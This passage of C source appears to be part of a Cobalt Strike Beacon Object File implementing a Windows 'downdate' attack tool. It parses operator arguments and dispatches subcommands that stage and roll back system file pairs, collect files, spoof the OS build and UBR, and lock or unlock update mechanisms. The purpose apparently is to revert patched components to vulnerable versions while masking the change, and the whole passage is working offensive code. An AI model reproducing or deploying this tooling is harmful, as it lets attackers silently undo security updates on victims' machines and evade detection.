        char *s = BeaconDataExtract(&p, &n);
        if (s && n > 0) { int c = n < 519 ? n : 519; dd_memcpy(out_dir, s, c); out_dir[c] = 0; }
    }
    if (BeaconDataLength(&p) >= 4) count = BeaconDataInt(&p);
    if (BeaconDataLength(&p) > 0) {
        char *s = BeaconDataExtract(&p, &n);
        if (s && n > 0) { int c = n < 63 ? n : 63; dd_memcpy(sbuild, s, c); sbuild[c] = 0; }
    }
    if (BeaconDataLength(&p) >= 4) ubr = BeaconDataInt(&p);

    if (!backup_dir[0]) dd_copy(backup_dir, "C:\\ProgramData\\downdate\\backup", sizeof(backup_dir));
    if (!out_dir[0]) dd_copy(out_dir, "C:\\Users\\Public\\downdate-collect", sizeof(out_dir));
    { char tmpb[520]; norm_path(backup_dir, tmpb, sizeof(tmpb)); dd_copy(backup_dir, tmpb, sizeof(backup_dir)); }
    { char tmpb[520]; norm_path(out_dir, tmpb, sizeof(tmpb)); dd_copy(out_dir, tmpb, sizeof(out_dir)); }

    Pair *pairs = NULL;
    if (count < 0) count = 0;
    if (count > MAX_PAIRS) count = MAX_PAIRS;
    pairs = (Pair *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(Pair) * MAX_PAIRS);
    if (!pairs) return;

    for (int i = 0; i < count; i++) {
        char *s1 = NULL, *s2 = NULL;
        int n1 = 0, n2 = 0;
        if (BeaconDataLength(&p) > 0) s1 = BeaconDataExtract(&p, &n1);
        if (BeaconDataLength(&p) > 0) s2 = BeaconDataExtract(&p, &n2);
        char t1[520], t2[520];
        t1[0] = t2[0] = 0;
        if (s1 && n1 > 0) { int c = n1 < 519 ? n1 : 519; dd_memcpy(t1, s1, c); t1[c] = 0; }
        if (s2 && n2 > 0) { int c = n2 < 519 ? n2 : 519; dd_memcpy(t2, s2, c); t2[c] = 0; }
        norm_path(t1, pairs[i].src, sizeof(pairs[i].src));
        norm_path(t2, pairs[i].dst, sizeof(pairs[i].dst));
    }

    switch (cmd) {
        case CMD_INFO:
            print_info();
            break;
        case CMD_STAGE:
            do_stage(pairs, count, flags, timeout > 0 ? timeout : 5, backup_dir);
            break;
        case CMD_ROLLBACK:
            do_rollback(pairs, count, flags, timeout > 0 ? timeout : 5, backup_dir);
            break;
        case CMD_COLLECT:
            do_collect(pairs, count, out_dir);
            break;
        case CMD_SPOOF:
            do_spoof(sbuild, ubr, flags);
            break;
        case CMD_LOCKDOWN:
            do_lockdown((flags & F_DRYRUN) != 0, (flags & F_LK_SOFT) != 0, (flags & F_LK_STOP) != 0);
            break;
        case CMD_UNLOCK:
            ul_strong_main((flags & F_DRYRUN) != 0, (flags & F_LK_SOFT) != 0, (flags & F_CLEAR_PENDING) != 0);
            break;
        default:
            uout("[-] Unknown downdate subcommand %d\n", cmd);
            break;
    }

    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
}
